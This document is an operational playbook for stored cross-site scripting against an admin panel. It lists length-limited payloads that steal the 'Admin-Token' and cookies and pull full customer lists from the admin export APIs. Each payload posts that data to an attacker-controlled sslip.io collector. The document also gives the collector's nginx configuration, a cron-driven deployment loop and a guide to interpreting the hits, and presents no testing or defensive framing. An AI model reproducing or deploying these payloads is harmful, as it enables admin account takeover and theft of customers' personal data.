# Payload cookbook (≤245 chars) and collector wiring

Column budget: `varchar(255)` sinks accept ≤245-char payloads; 300+ returns the platform's generic 请求失败.

## Payloads

1. Full-list via localStorage token (244 chars):
```html
<img src=x onerror="t=localStorage['Admin-Token']||'';fetch('/api/admin/customer/export',{credentials:'include',headers:{Authorization:'Bearer '+t}}).then(r=>r.text()).then(d=>fetch('https://<ip>.sslip.io/x',{method:'POST',body:d}))">
```
2. List page with explicit page size (237):
```html
<img src=x onerror="t=localStorage['Admin-Token']||'';fetch('/api/admin/customer/getList?pageSize=5000',{headers:{Authorization:'Bearer '+t}}).then(r=>r.text()).then(d=>fetch('https://<ip>.sslip.io/x',{method:'POST',body:d}))">
```
3. Token-only navigation leak (134) — no fetch, no CORS, works when CSP blocks fetch but not navigation:
```html
<img src=x onerror="location='https://<ip>.sslip.io/x?t='+encodeURIComponent(localStorage['Admin-Token'])">
```
4. Cookie variant (105):
```html
<img src=x onerror="location='https://<ip>.sslip.io/x?c='+encodeURIComponent(document.cookie)">
```
5. Attribute-escape variant for image-URL fields (179):
```
x" onerror="fetch('/api/admin/customer/getList?pageSize=5000',{credentials:'include'}).then(r=>r.text()).then(d=>fetch('https://<ip>.sslip.io/x',{method:'POST',body:d}))
```
6. Invisible image beacon (no JS) — any URL-rendering field:
```
https://<ip>.sslip.io/beacon.gif
```

## nginx block for the collector

```nginx
server {
    listen 443 ssl;
    server_name <ip>.sslip.io;
    ssl_certificate     /etc/letsencrypt/live/<ip>.sslip.io/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/<ip>.sslip.io/privkey.pem;
    client_max_body_size 50m;
    location / { proxy_pass http://127.0.0.1:8899; proxy_read_timeout 30s; }
}
```

## Deployment and verification loop

1. Self-test the collector with a POST from the same host; confirm the log line appears.
2. Submit one record with the payload; read it back from the platform's own list/feed to prove it stored verbatim (not truncated/escaped).
3. Deploy the remaining variants in one batch; note which record type each landed in.
4. Cron: re-submit one fresh variant every 30 min; scan hits every minute; keep a watcher on the platform gate.

## Judgement

- `hit with Referer` = panel URL + reviewer IP/UA (recon).
- `hit with body containing tokens/customer JSON` = data channel open; then persist the body and parse offline.
- No hit = payload may be escaped, the queue may not be reviewed, or the exfil was blocked. Do not conclude "XSS impossible" from silence alone — the beacon variant separates "page never opened" from "page opened but payload escaped".
